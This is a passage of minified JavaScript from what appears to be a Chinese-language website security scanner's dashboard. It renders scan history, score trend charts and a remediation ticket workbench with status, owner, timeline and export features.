style="margin-bottom:16px">';a+='<div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px">',a+='<div class="card-title"> 历史对比</div>',a+='<button class="fixer-btn secondary" style="height:32px;padding:0 12px;font-size:12px" onclick="cancelHistoryCompare()">关闭</button>',a+="</div>",a+='<div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;margin-bottom:12px">',a+='<div style="background:var(--bg);border-radius:2px;padding:10px;text-align:center">',a+='<div style="font-size:12px;color:var(--text-secondary)">'+w(i.created_at||i.time||"")+"</div>",a+='<div style="font-size:24px;font-weight:800;color:'+si(i.score)+'">'+(i.score||0)+"</div>",a+="</div>",a+='<div style="background:var(--bg);border-radius:2px;padding:10px;text-align:center">',a+='<div style="font-size:12px;color:var(--text-secondary)">'+w(r.created_at||r.time||"")+"</div>",a+='<div style="font-size:24px;font-weight:800;color:'+si(r.score)+'">'+(r.score||0)+"</div>",a+="</div>",a+="</div>",a+='<div style="font-size:13px;margin-bottom:8px">分数变化：'+(s.scoreDelta>0?"+":"")+s.scoreDelta+" "+(s.scoreDelta>0||s.scoreDelta<0?"":"->")+"</div>",s.newIssues.length&&(a+='<div style="font-size:12px;color:var(--danger);margin-bottom:6px">新增问题（'+s.newIssues.length+"）</div>",s.newIssues.forEach(function(n){a+='<div style="font-size:12px;padding:4px 8px;background:rgba(199,84,80,0.08);border-radius:2px;margin-bottom:4px">'+w(n.name||n)+"</div>"})),s.fixedIssues.length&&(a+='<div style="font-size:12px;color:var(--success);margin-bottom:6px;margin-top:8px"> 已修复问题（'+s.fixedIssues.length+"）</div>",s.fixedIssues.forEach(function(n){a+='<div style="font-size:12px;padding:4px 8px;background:rgba(115,201,144,0.08);border-radius:2px;margin-bottom:4px">'+w(n.name||n)+"</div>"})),!s.newIssues.length&&!s.fixedIssues.length&&(a+='<div style="font-size:12px;color:var(--text-secondary);text-align:center">两次扫描结果一致，无变化</div>'),a+="</div>";let o=pt("scan-history-list");o&&(o.innerHTML=a),Xe("history-pagination","none")}).catch(function(){I("加载失败")})}function ao(e,t){let i=(e.findings||[]).map(function(o){return o.name||o}),r=(t.findings||[]).map(function(o){return o.name||o}),s=[],a=[];return r.forEach(function(o){i.indexOf(o)===-1&&s.push({name:o})}),i.forEach(function(o){r.indexOf(o)===-1&&a.push({name:o})}),{scoreDelta:(t.score||0)-(e.score||0),newIssues:s,fixedIssues:a}}function vr(e){let t=document.getElementById("history-trend-wrap"),i=document.getElementById("history-trend-chart");if(!t||!i)return;let r=e.slice(0,5).reverse();if(r.length<2){t.style.display="none";return}t.style.display="block";let s=i.clientWidth||300,a=60,o=4,n=100,l=r.map(function(c,p){let v=o+p/(r.length-1)*(s-o*2),m=a-o-(c.score||0)/n*(a-o*2);return{x:Math.round(v),y:Math.round(m),score:c.score||0}}),u='<svg width="'+s+'" height="'+a+'" style="overflow:visible">';u+='<line x1="'+o+'" y1="'+a/2+'" x2="'+(s-o)+'" y2="'+a/2+'" stroke="var(--border)" stroke-width="1" stroke-dasharray="2,2"/>';let h=l.map(function(c,p){return(p===0?"M":"L")+c.x+","+c.y}).join(" ");u+='<path d="'+h+'" fill="none" stroke="var(--primary)" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>',l.forEach(function(c){let p=c.score>=75?"#73c990":c.score>=50?"#f0a732":"#c75450";u+='<circle cx="'+c.x+'" cy="'+c.y+'" r="3" fill="'+p+'"/>'}),u+="</svg>",i.innerHTML=u}function $t(e){e=e||1,hi=e;let t=pt("scan-history-list");if(t){if(!me()){t.innerHTML='<p style="text-align:center;color:var(--text-lighter);padding:20px 0">请先登录查看扫描历史</p>',Xe("history-pagination","none");return}t.innerHTML='<p style="text-align:center;color:var(--text-lighter);padding:20px 0">正在读取扫描历史...</p>',pe("/api/history?limit=50").then(function(i){return i.json()}).then(function(i){let r=(i.data||i).history||[];if(r.length===0){t.innerHTML=`<div style="text-align:center;color:var(--text-lighter);padding:30px 0"><div style="font-size:13px">暂无扫描记录</div><div style="font-size:12px;margin-top:6px">点首页「开始体检」试试</div><div style="margin-top:12px"><button class="fixer-btn primary" onclick="navigateTo('scan')">开始体检</button></div></div>`,Xe("history-pagination","none");let l=document.getElementById("history-trend-wrap");l&&(l.style.display="none");return}vr(r);let s=Math.ceil(r.length/_i),a=(e-1)*_i,o=r.slice(a,a+_i),n="";xt||(n+='<div style="text-align:right;margin-bottom:8px">',n+='<button class="fixer-btn secondary" style="height:28px;padding:0 10px;font-size:12px" onclick="toggleHistoryCompareMode()"> 对比模式</button>',n+="</div>"),o.forEach(function(l,u){let h=a+u,c=l.score>=75?"var(--success)":l.score>=50?"var(--warning)":"var(--danger)",p=(r[h+1]||{}).score,v="";if(typeof p=="number"&&(v=(l.score||0)>p?' <span style="color:var(--success);font-size:12px"></span>':(l.score||0)<p?' <span style="color:var(--danger);font-size:12px"></span>':' <span style="color:var(--text-lighter);font-size:12px">-></span>'),xt){let m=He.indexOf(h)>=0?"checked":"";n+='<label class="menu-item" style="margin-bottom:6px;cursor:pointer;display:flex;align-items:center;gap:10px">',n+='<input type="checkbox" '+m+' onchange="onHistorySelect('+h+')" style="width:16px;height:16px;accent-color:var(--primary)">',n+='<div style="flex:1">',n+='<div style="font-weight:600;font-size:14px">'+w(l.url||l.host||"")+"</div>",n+='<div style="font-size:12px;color:var(--text-light)">'+w(l.created_at||l.time||"")+" &middot; 发现 "+(l.findings_count||0)+" 个问题</div>",n+="</div>",n+='<div style="font-size:20px;font-weight:800;color:'+c+'">'+(l.score||0)+v+"</div>",n+="</label>"}else n+='<div class="menu-item" style="margin-bottom:6px;cursor:pointer" onclick="restoreScanFromHistory('+h+')" role="button" tabindex="0" aria-label="恢复 '+w(l.url||l.host||"")+' 的扫描结果">',n+='<div style="flex:1">',n+='<div style="font-weight:600;font-size:14px">'+w(l.url||l.host||"")+"</div>",n+='<div style="font-size:12px;color:var(--text-light)">'+w(l.created_at||l.time||"")+" &middot; 发现 "+(l.findings_count||0)+" 个问题</div>",n+="</div>",n+='<div style="font-size:20px;font-weight:800;color:'+c+'">'+(l.score||0)+v+"</div>",n+="</div>"}),t.innerHTML=n,qi("history-pagination",e,s,"renderScanHistory")}).catch(function(){t.innerHTML='<p style="text-align:center;color:var(--danger);padding:20px 0">加载失败，请检查网络</p>'})}}function oo(e){pe("/api/history?limit=50").then(function(t){return t.json()}).then(function(t){let i=(t.data||t).history||[];if(!i[e])return;let r=i[e];Be("scan");let s=document.getElementById("scan-url");s&&(s.value=r.url||""),I('已填入历史网址，点击"下一步"重新扫描')}).catch(function(){I("加载历史记录失败")})}function Yi(){if(!me()){bt("stat-scan-count","0"),bt("stat-avg-score","-"),bt("stat-fixed-count","0");return}pe("/api/history?limit=50").then(function(e){return e.json()}).then(function(e){let t=e&&e.data||e||{},i=t.history||[],r=t.stats||{scan_count:i.length,fixed_count:0},s=document.getElementById("stat-scan-count"),a=document.getElementById("stat-avg-score"),o=document.getElementById("stat-fixed-count");if(s&&(s.textContent=r.scan_count||i.length),a)if(i.length===0)a.textContent="-";else{let n=i.reduce(function(l,u){return l+(u.score||0)},0);a.textContent=Math.round(n/i.length)}o&&(o.textContent=r.fixed_count||0)}).catch(function(){})}window.startScanDirect=Gi;window.startScan=Ji;window.updateScanStartState=wt;window.dismissHomeOnboarding=ua;window.downloadAuditReport=ma;window.runAuditWorkbench=ha;window.fillAuditTargetFromScan=va;window.goVerifyStep2=Ba;window.cancelScan=Fa;window.quickDemo=Ia;window.showFullScanDetail=La;window.downloadReport=la;window.toggleReportDropdown=ca;window.showBatchScanModal=Ea;window.closeBatchScanModal=Ca;window.doBatchScan=za;window.copyToken=Ra;window.selectVerifyMethod=Aa;window.confirmVerification=Ma;window.skipVerification=Oa;window.loadPublicDemo=ba;window.goToFixerWithScanResult=Va;window.switchFixLang=Ga;window.clearScanHistory=to;window.cancelHistoryCompare=no;window.doHistoryCompare=so;window.addMonitorTarget=aa;window.scanRedirectTarget=Da;window.copyFixCode=Ta;window.renderResult=Ht;window.selectFinding=pr;window.toggleFinding=Wa;window.shareResult=Ua;window.showPdfDownloadTip=qa;window.restoreScanFromHistory=oo;window.updateProfileStats=Yi;window.renderScanHistory=$t;window.renderMonitorTargets=Vi;window.renderHistoryTrendChart=vr;window.toggleHistoryCompareMode=io;window.onHistorySelect=ro;window.removeMonitorTarget=oa;window.generateFixFromResult=Za;window.verifyFix=eo;window.downloadAllFixes=Qa;window.downloadFixCode=Ya;window.copyFixCodeByLang=Ka;window.switchFixPlatform=Ja;window.switchPublicFixTab=xa;window.doPublicDemoFix=wa;window.renderFixComparison=sr;window.showAutoFixDialog=ka;window.closeAutoFixDialog=_a;window.executeAutoFix=Sa;window.retryScan=Na;window.retryScanWithUrl=Ha;window.backToScanInput=$a;window.calculateScore=Pa;window.loadDashboard=ga;window.loadTrend=nr;window.drawTrendChart=rr;window.renderRadarChart=Kn;window.buildRadarSvg=cr;window.animateScoreProgress=Yn;window.simulateCSRF=na;window.simulateXSS=ra;window.simulateClickjacking=sa;window.updateStage=pi;window.animateStages=or;window.finishStages=Ze;window.startProgressAnimation=lr;window.stopProgressAnimation=Oi;window.setScanProgress=dr;window.updateScanCreditsHint=tr;window.loadTrendChart=function(e){e=e||30;let t=document.getElementById("trend-chart");if(!t)return;document.querySelectorAll(".trend-range").forEach(function(r){let s=parseInt(r.getAttribute("data-days"),10)===e;r.style.background=s?"#4b6eaf":"#45494a",r.style.color=s?"#fff":"#808080",r.style.borderColor=s?"#4b6eaf":"#555555"});let i=new Date;i.setDate(i.getDate()-e),i.setHours(0,0,0,0),ye("/api/trend?limit="+e).then(function(r){if(!r||!r.success){t.innerHTML="<span>暂无趋势数据</span>";return}let s=r.data&&r.data.series?r.data.series:{},a=Object.keys(s);if(a.length===0){t.innerHTML="<span>扫描几个目标后，即可查看分数变化趋势。</span>";return}let o={},n=0;if(a.forEach(function(h){(s[h]||[]).forEach(function(c){let p=c.time?c.time.replace(" ","T"):"",v=new Date(p);if(!v||isNaN(v.getTime())||v<i)return;n++;let m=p.split("T")[0];o[m]||(o[m]={sum:0,count:0}),o[m].sum+=typeof c.score=="number"?c.score:parseInt(c.score,10)||0,o[m].count++})}),n===0){t.innerHTML="<span>扫描几个目标后，即可查看分数变化趋势。</span>";return}let l=Object.keys(o).sort(),u=l.map(function(h){return Math.round(o[h].sum/o[h].count)});t.innerHTML=lo(u,l)}).catch(function(r){t.innerHTML="<span>加载趋势失败，请稍后重试</span>"})};function lo(e,t,i){if(!e||e.length===0)return"<span>暂无数据</span>";let r=640,s=120,a={top:10,right:10,bottom:24,left:30},o=r-a.left-a.right,n=s-a.top-a.bottom,l=Math.max(0,Math.min.apply(null,e)-5),h=Math.min(100,Math.max.apply(null,e)+5)-l||1;function c(O){return a.left+O/(e.length-1||1)*o}function p(O){return a.top+n-(O-l)/h*n}let v="M"+e.map(function(O,j){return c(j).toFixed(1)+" "+p(O).toFixed(1)}).join(" L"),m=v+" L"+c(e.length-1).toFixed(1)+" "+(s-a.bottom).toFixed(1)+" L"+c(0).toFixed(1)+" "+(s-a.bottom).toFixed(1)+" Z",f=e.map(function(O,j){return'<circle cx="'+c(j).toFixed(1)+'" cy="'+p(O).toFixed(1)+'" r="2.5" fill="#4b6eaf"/>'}).join(""),y=t[0]?t[0].slice(5):"",b=t[t.length-1]?t[t.length-1].slice(5):"",k=e[e.length-1],x=c(e.length-1),z=p(k),C='<rect x="'+(x-16)+'" y="'+(z-18)+'" width="32" height="14" rx="2" fill="#4b6eaf"/>',R='<text x="'+x+'" y="'+(z-8)+'" text-anchor="middle" font-size="9" fill="#fff">'+k+"</text>";return'<svg viewBox="0 0 '+r+" "+s+'" style="width:100%;height:100%"><defs><linearGradient id="trendGrad" x1="0" y1="0" x2="0" y2="1"><stop offset="0%" stop-color="#4b6eaf" stop-opacity="0.35"/><stop offset="100%" stop-color="#4b6eaf" stop-opacity="0.05"/></linearGradient></defs><rect x="'+a.left+'" y="'+a.top+'" width="'+o+'" height="'+n+'" fill="rgba(0,0,0,0.1)" rx="2"/><path d="'+m+'" fill="url(#trendGrad)"/><path d="'+v+'" fill="none" stroke="#4b6eaf" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>'+f+C+R+'<text x="'+a.left+'" y="'+(s-6)+'" font-size="10" fill="#808080">'+w(y)+'</text><text x="'+(r-a.right)+'" y="'+(s-6)+'" text-anchor="end" font-size="10" fill="#808080">'+w(b)+"</text></svg>"}window.addEventListener("load",function(){Lt();let e=document.getElementById("scan-url");e&&e.addEventListener("input",Lt);let t=document.getElementById("auth-check-step1");t&&t.addEventListener("change",Lt);let i=document.getElementById("auth-check");i&&i.addEventListener("change",Lt)});function co(e){let t=Object.assign({},e);const i=new Set;return{getState(){return t},setState(r){t=Object.assign({},t,r),i.forEach(function(s){try{s(t)}catch(a){console.error("store subscriber error:",a)}})},subscribe(r){return i.add(r),function(){i.delete(r)}}}}const be=co({tickets:[],ticketFilter:"pending",ticketCollaborators:[],user:null});async function po(){const e=await Promise.all([ss(),os().catch(function(){return{members:[]}})]),t=e[0],i=e[1],r=t&&t.data?t.data:t,s=i&&i.data?i.data:i,a=r&&r.tickets?r.tickets:[],o=s&&s.members?s.members:[];return be.setState({tickets:a,ticketCollaborators:o}),t}function uo(e){be.setState({ticketFilter:e})}function fo(){const e=be.getState();return e.tickets.filter(function(t){return t.status===e.ticketFilter})}function ft(e){return be.getState().tickets.find(function(i){return i.id===e})||null}async function go(e,t){const i=await jt(e,{status:t}),s=be.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,{status:t}):a});return be.setState({tickets:s}),i}async function vo(e,t){const i=await jt(e,{notes:t}),s=be.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,{notes:t}):a});return be.setState({tickets:s}),i}async function ho(e,t){const i=await jt(e,{owner:t}),s=be.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,{owner:t}):a});return be.setState({tickets:s}),i}async function mo(e,t){const i=await jt(e,t),s=be.getState().tickets.map(function(a){return a.id===e?Object.assign({},a,t):a});return be.setState({tickets:s}),i}async function bo(e){const t=await Pn(e),r=be.getState().tickets.filter(function(s){return s.id!==e});return be.setState({tickets:r}),t}async function yo(e,t){const i=[];for(let a=0;a<e.length;a++)i.push(await jt(e[a],{status:t}));const s=be.getState().tickets.map(function(a){return e.indexOf(a.id)!==-1?Object.assign({},a,{status:t}):a});return be.setState({tickets:s}),i}async function xo(e){const t=[];for(let s=0;s<e.length;s++)t.push(await Pn(e[s]));const r=be.getState().tickets.filter(function(s){return e.indexOf(s.id)===-1});return be.setState({tickets:r}),t}async function wo(e){const t=await Se("/api/fix-tickets/"+e+"/verify",{rescan:!0});return be.setState({lastVerifiedAt:Date.now()}),t}async function ko(e,t){return as(e,t)}const tt={severityClass:function(e){return e==="high"||e==="critical"?"high":e==="medium"?"medium":"low"},severityLabel:function(e){return{critical:"严重",high:"高危",medium:"中危",low:"低危"}[e]||e},statusLabel:function(e){return{pending:"待修复",confirmed:"已确认",applying:"应用中",in_progress:"修复中",fixed:"已修复",failed:"修复失败",rolled_back:"已回滚",ignored:"已忽略"}[e]||e}};let yn=!1;function Qi(e,t){const i=String((e==null?void 0:e.status)||"").toLowerCase(),r=String((e==null?void 0:e.severity)||"").toLowerCase(),s=Array.isArray(t)?t:[],a=s.filter(h=>h.status==="done").length,o=s.find(h=>h.status==="failed"),n=[...s].reverse().find(h=>h.status==="done"&&h.time);let l="工单已进入整改流程，建议继续推进修复与复测。",u="先确认修复方案，再安排应用和复测。";return i==="fixed"?(l="工单已完成修复闭环，建议保留复测记录与变更证据。",u="归档本次修复结果，并将同类问题纳入后续版本基线。"):i==="failed"?(l="本次修复未通过验证，需要回看失败原因后重新推进。",u="优先检查变更是否完整生效，再安排二次修复和复测。"):i==="rolled_back"?(l="当前工单已回滚，建议先恢复稳定状态再评估新的修复方案。",u="确认回滚影响范围，补齐更稳的修复计划后再重新应用。"):i==="applying"||i==="in_progress"?(l="修复正在推进中，当前重点是确认变更落地并尽快复测。",u="等待配置或代码变更生效后，立即发起复测验证。"):i==="confirmed"&&(l="问题已确认，建议尽快进入实施阶段，避免风险长期暴露。",u="将修复动作落到配置、代码或访问控制上，并保留变更记录。"),(r==="critical"||r==="high")&&i!=="fixed"&&(u="该项等级较高，建议优先安排处理窗口并同步复测计划。"),{headline:l,nextStep:u,progressText:"已完成 "+a+"/"+s.length+" 个闭环阶段",latestTime:n?n.time:"",failedLabel:o?o.label:""}}function hr(e){return(Array.isArray(e)?e:[]).map(function(i){const r=Qi(i,[]);return["工单 #"+i.id,"名称: "+(i.finding_name||""),"等级: "+(tt.severityLabel(i.severity)||i.severity||""),"状态: "+(tt.statusLabel(i.status)||i.status||""),"负责人: "+(i.owner||"未指定"),"处理人: "+(i.assignee||"未指定"),"复核人: "+(i.reviewer||"未指定"),"来源 URL: "+(i.url||""),"备注: "+(i.notes||"无"),"闭环摘要: "+r.headline,"下一步: "+r.nextStep].join(`
`)}).join(`

--------------------

`)}function _o(e){if(yn)return;yn=!0;const t=document.body;t&&(t.addEventListener("click",So),t.addEventListener("change",Eo))}function So(e){if(e.target.closest(".ticket-checkbox")||e.target.closest(".ticket-check"))return;const t=e.target.closest("[data-action]");if(!t)return;const i=t.dataset.action,r=t.dataset.id?parseInt(t.dataset.id,10):null,s=t.dataset.status||null;switch(i){case"switch-ticket-tab":s&&Co(s);break;case"show-detail":r&&Et(r);break;case"verify":r&&Ho(r);break;case"edit-notes":r&&Ao(r);break;case"open-fixer":r&&yr(r);break;case"open-report":r&&Ro(r);break;case"copy-summary":r&&Po(r);break;case"edit-owner":r&&Oo(r);break;case"edit-collaborators":r&&Mo(r);break;case"export-ticket":r&&Fo(r);break;case"delete":r&&Bo(r);break;case"batch-update":s&&zo(s);break;case"batch-delete":To();break;case"batch-export":Io();break;case"toggle-select-all":br(t);break}}function Eo(e){const t=e.target;if(t.classList.contains("ticket-checkbox")){en();return}const i=t.closest("[data-action]");if(!i)return;const r=i.dataset.action,s=i.dataset.id?parseInt(i.dataset.id,10):null;switch(r){case"change-status":s&&Lo(s,t.value);break;case"toggle-select-all":br(t);break}}function Co(e){uo(e),document.querySelectorAll(".ticket-tab").forEach(function(t){t.classList.toggle("active",t.dataset.status===e)}),mr()}function Qe(){if(!me()){Xe("ticket-workbench","none"),Xe("ticket-empty","block"),Xe("ticket-batch-bar","none"),Tn("ticket-empty",'<div class="ticket-empty"><div class="ticket-empty-icon"></div><p>请先登录查看工单</p></div>');return}return po().then(function(){mr()}).catch(function(e){I("加载工单失败: "+e.message,"error")})}function mr(){let e=document.getElementById("ticket-list"),t=document.getElementById("ticket-empty"),i=document.getElementById("ticket-batch-bar"),r=document.getElementById("ticket-workbench"),s=document.getElementById("ticket-detail-panel");if(!e)return;let a=fo();if(a.length===0){e.innerHTML="",t&&(t.style.display="block"),i&&(i.style.display="none"),r&&(r.style.display="none"),s&&(s.innerHTML='<div class="ticket-detail-empty">选择左侧工单查看详情</div>');return}t&&(t.style.display="none"),i&&(i.style.display="flex"),r&&(r.style.display="flex");let o="";a.forEach(function(n){let l=tt.severityClass(n.severity),u=tt.severityLabel(n.severity),h=tt.statusLabel(n.status);o+='<tr class="ticket-row" data-action="show-detail" data-id="'+n.id+'">',o+='<td><label class="ticket-check"><input type="checkbox" class="ticket-checkbox" value="'+n.id+'"></label></td>',o+='<td class="ticket-title-cell">'+w(n.finding_name)+"</td>",o+='<td><span class="ticket-severity '+l+'">'+u+"</span></td>",o+='<td><span class="ticket-status-badge">'+h+"</span></td>",o+='<td class="ticket-date-cell">'+(n.created_at||"")+"</td>",o+="</tr>"}),e.innerHTML=o,en()}function Et(e){let t=ft(e);if(!t)return;let i=document.getElementById("ticket-detail-panel");if(!i)return;let r=tt.severityClass(t.severity),s=tt.severityLabel(t.severity),a=tt.statusLabel(t.status),o='<div class="ticket-detail-header">';o+='<div class="ticket-detail-title">'+w(t.finding_name)+"</div>",o+='<div class="ticket-detail-badges"><span class="ticket-severity '+r+'">'+s+'</span><span class="ticket-status-badge">'+a+"</span></div>",o+="</div>",o+='<div class="ticket-detail-meta">工单 #'+t.id+(t.scan_id?" · 扫描 #"+t.scan_id:"")+" · "+(t.created_at||"")+"</div>",o+='<div class="ticket-owner-bar"><div class="ticket-owner-chip">负责人：'+w(t.owner||"未指定")+"</div>",o+='<div class="ticket-owner-chip">处理人：'+w(t.assignee||"未指定")+"</div>",o+='<div class="ticket-owner-chip">复核人：'+w(t.reviewer||"未指定")+"</div>",o+='<div class="ticket-owner-chip subtle">目标：'+w(t.target_host||t.url||"未记录")+"</div></div>",o+='<div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:8px">',o+='<div style="background:rgba(75,110,175,0.12);color:var(--primary-light);border:1px solid rgba(75,110,175,0.28);padding:4px 10px;border-radius:999px;font-size:12px">建议：'+(t.status==="fixed"?"尽快复测确认":t.status==="failed"?"回看失败原因并回滚":t.status==="applying"?"等待变更生效后复测":"推进修复并保留变更记录")+"</div>",o+='<div style="background:rgba(75,110,175,0.12);color:var(--primary-light);border:1px solid rgba(75,110,175,0.28);padding:4px 10px;border-radius:999px;font-size:12px">优先级：'+s+"</div>",t.finding_type&&(o+='<div style="background:rgba(75,110,175,0.12);color:var(--primary-light);border:1px solid rgba(75,110,175,0.28);padding:4px 10px;border-radius:999px;font-size:12px">类型：'+w(t.finding_type)+"</div>"),o+="</div>";let n=Qi(t,[]);if(o+='<div class="ticket-closure-card">',o+='<div class="ticket-closure-title">闭环摘要</div>',o+='<div class="ticket-closure-headline">'+w(n.headline)+"</div>",o+='<div class="ticket-closure-progress">'+w(n.progressText)+"</div>",o+='<div class="ticket-closure-next">下一步：'+w(n.nextStep)+"</div>",o+="</div>",o+='<div class="ticket-detail-section"><div class="ticket-detail-label">修复闭环</div>',o+='<div class="ticket-timeline" id="ticket-timeline-'+t.id+'"><div class="ticket-timeline-loading">正在读取时间线...</div></div></div>',o+='<div class="ticket-detail-section"><div class="ticket-detail-label">操作历史</div><div class="ticket-activity-list" id="ticket-activity-'+t.id+'"><div class="ticket-timeline-loading">正在读取操作历史...</div></div></div>',t.fix_code&&(o+='<div class="ticket-detail-section"><div class="ticket-detail-label">修复代码</div><pre class="ticket-detail-code">'+w(t.fix_code)+"</pre></div>"),t.url&&(o+='<div class="ticket-detail-section"><div class="ticket-detail-label">漏洞位置</div><code class="ticket-detail-url">'+w(t.url)+"</code></div>"),t.notes&&(o+='<div class="ticket-detail-section"><div class="ticket-detail-label">备注</div><div class="ticket-detail-notes">'+w(t.notes)+"</div></div>"),t.diff_summary&&t.diff_summary!=="{}")try{let l=JSON.parse(t.diff_summary);o+='<div class="ticket-detail-section"><div class="ticket-detail-label">复测结果</div>',o+='<div class="ticket-diff-summary">',l.verified_fixed&&(o+='<div class="ticket-diff-item success">已验证修复</div>'),l.summary&&(o+='<div class="ticket-diff-stats">消除 '+(l.summary.eliminated_count||0)+" · 新增 "+(l.summary.new_count||0)+" · 保留 "+(l.summary.retained_count||0)+"</div>",o+='<div class="ticket-diff-score">评分变化：'+(l.before_score||0)+" → "+(l.after_score||0)+" ("+(l.score_delta>0?"+":"")+l.score_delta+")</div>"),o+="</div></div>"}catch{}o+='<div class="ticket-detail-actions">',o+='<select class="ticket-status-select" data-action="change-status" data-id="'+t.id+'" title="选择当前修复进度">',o+='<option value="pending"'+(t.status==="pending"?" selected":"")+">待修复</option>",o+='<option value="confirmed"'+(t.status==="confirmed"?" selected":"")+">已确认</option>",o+='<option value="applying"'+(t.status==="applying"?" selected":"")+">应用中</option>",o+='<option value="in_progress"'+(t.status==="in_progress"?" selected":"")+">修复中</option>",o+='<option value="fixed"'+(t.status==="fixed"?" selected":"")+">已修复</option>",o+='<option value="failed"'+(t.status==="failed"?" selected":"")+">修复失败</option>",o+='<option value="rolled_back"'+(t.status==="rolled_back"?" selected":"")+">已回滚</option>",o+='<option value="ignored"'+(t.status==="ignored"?" selected":"")+">已忽略</option>",o+="</select>",o+='<button class="ticket-btn primary" data-action="verify" data-id="'+t.id+'">复测验证</button>',o+='<button class="ticket-btn secondary" data-action="open-fixer" data-id="'+t.id+'">去修复器</button>',o+='<button class="ticket-btn secondary" data-action="open-report" data-id="'+t.id+'">回到报告</button>',o+='<button class="ticket-btn secondary" data-action="copy-summary" data-id="'+t.id+'">复制摘要</button>',o+='<button class="ticket-btn secondary" data-action="edit-owner" data-id="'+t.id+'">负责人</button>',o+='<button class="ticket-btn secondary" data-action="edit-collaborators" data-id="'+t.id+'">分派协同</button>',o+='<button class="ticket-btn secondary" data-action="edit-notes" data-id="'+t.id+'">备注</button>',o+='<button class="ticket-btn secondary" data-action="export-ticket" data-id="'+t.id+'">导出工单</button>',o+='<button class="ticket-btn danger" data-action="delete" data-id="'+t.id+'">删除</button>',o+="</div>",i.innerHTML=o,jo(t.id),document.querySelectorAll(".ticket-row").forEach(function(l){l.classList.toggle("selected",parseInt(l.dataset.id)===e)})}function en(){let e=document.querySelectorAll(".ticket-checkbox:checked"),t=document.getElementById("ticket-selected-count");t&&(t.textContent="已选 "+e.length+" 项")}function br(e){let t=e?e.checked:!1;document.querySelectorAll(".ticket-checkbox").forEach(function(i){i.checked=t}),document.querySelectorAll('[data-action="toggle-select-all"]').forEach(function(i){i.checked=t}),en()}function tn(){let e=[];return document.querySelectorAll(".ticket-checkbox:checked").forEach(function(t){e.push(parseInt(t.value,10))}),e}function zo(e){let t=tn();if(t.length===0){I("请先选择工单","error");return}yo(t,e).then(function(){return I("已批量更新 "+t.length+" 个工单","success"),Qe()}).catch(function(i){I("批量更新失败: "+i.message,"error")})}function To(){let e=tn();if(e.length===0){I("请先选择工单","error");return}confirm("确定删除选中的 "+e.length+" 个工单？")&&xo(e).then(function(){return I("已批量删除 "+e.length+" 个工单","success"),Qe()}).catch(function(t){I("批量删除失败: "+t.message,"error")})}function Io(){let e=tn();if(e.length===0){I("请先选择工单","error");return}let i=be.getState().tickets.filter(function(n){return e.indexOf(n.id)!==-1}),r=hr(i);const s=new Blob([r],{type:"text/plain;charset=utf-8"}),a=URL.createObjectURL(s),o=document.createElement("a");o.href=a,o.download="ticket-summary-"+new Date().toISOString().slice(0,10)+".txt",document.body.appendChild(o),o.click(),o.remove(),setTimeout(function(){URL.revokeObjectURL(a)},1e3),I("已导出 "+e.length+" 个工单摘要","success")}function Lo(e,t){go(e,t).then(function(){return I("状态已更新","success"),Qe().then(function(){Et(e)})}).catch(function(i){I("更新失败: "+i.message,"error")})}function Bo(e){confirm("确定删除该工单？")&&bo(e).then(function(){I("工单已删除","success");let t=document.getElementById("ticket-detail-panel");return t&&(t.innerHTML='<div class="ticket-detail-empty">选择左侧工单查看详情</div>'),Qe()}).catch(function(t){I("删除失败: "+t.message,"error")})}function Ao(e){let t=ft(e),i=prompt("编辑备注:",t&&t.notes?t.notes:"");i!==null&&vo(e,i).then(function(){return I("备注已保存","success"),Qe().then(function(){Et(e)})}).catch(function(r){I("保存失败: "+r.message,"error")})}function Oo(e){let t=ft(e),i=be.getState(),r=Array.isArray(i.ticketCollaborators)?i.ticketCollaborators:[],s=r.length?`
可选成员: `+r.join(" / "):"",a=prompt("设置负责人:"+s,t&&t.owner?t.owner:"");a!==null&&ho(e,a).then(function(){return I("负责人已更新","success"),Qe().then(function(){Et(e)})}).catch(function(o){I("更新失败: "+o.message,"error")})}function Mo(e){let t=ft(e),i=be.getState(),r=Array.isArray(i.ticketCollaborators)?i.ticketCollaborators:[],s=r.length?`
可选成员: `+r.join(" / "):"",a=prompt("设置处理人:"+s,t&&t.assignee?t.assignee:"");if(a===null)return;let o=prompt("设置复核人:"+s,t&&t.reviewer?t.reviewer:"");o!==null&&mo(e,{assignee:a,reviewer:o}).then(function(){return I("协同分派已更新","success"),Qe().then(function(){Et(e)})}).catch(function(n){I("更新失败: "+n.message,"error")})}function yr(e){let t=ft(e);if(t){try{t.url&&window.localStorage&&localStorage.setItem("vs_fixer_ticket",JSON.stringify({ticket_id:t.id,scan_id:t.scan_id||null,url:t.url,finding_name:t.finding_name||"",finding_type:t.finding_type||"",severity:t.severity||"low"}))}catch{}typeof window.navigateTo=="function"?window.navigateTo("fixer"):window.location.hash="#page-fixer"}}function Ro(e){ft(e)&&(typeof window.navigateTo=="function"?window.navigateTo("home"):window.location.hash="#page-home")}function Po(e){let t=ft(e);if(!t)return;let i=hr([t])+`
备注: `+(t.notes||"");Ft(i).then(function(){I("工单摘要已复制")})}function Fo(e){ko(e,"markdown").then(function(t){return t.blob().then(function(i){const r=URL.createObjectURL(i),s=document.createElement("a");s.href=r,s.download="fix-ticket-"+e+".md",document.body.appendChild(s),s.click(),s.remove(),setTimeout(function(){URL.revokeObjectURL(r)},1e3),I("工单导出已开始","success")})}).catch(function(){I("导出失败","error")})}function jo(e){let t=document.getElementById("ticket-timeline-"+e),i=document.getElementById("ticket-activity-"+e);t&&ye("/api/fix-tickets/"+e+"/timeline").then(function(r){let s=r&&r.data?r.data:r;if(!s||!s.timeline){t.innerHTML='<div class="ticket-timeline-empty">暂无时间线数据</div>',i&&(i.innerHTML='<div class="ticket-timeline-empty">暂无操作记录</div>');return}let a='<div class="ticket-timeline-steps">';s.timeline.forEach(function(n,l){let u="step-"+n.status,h={done:"✓",doing:"●",pending:"○",failed:"✗",rolled_back:"↩"}[n.status]||"○";a+='<div class="ticket-timeline-step '+u+'">',a+='<div class="ticket-timeline-icon">'+h+"</div>",a+='<div class="ticket-timeline-content">',a+='<div class="ticket-timeline-label">'+w(n.label)+"</div>",n.time&&(a+='<div class="ticket-timeline-time">'+w(n.time)+"</div>"),a+="</div></div>",l<s.timeline.length-1&&(a+='<div 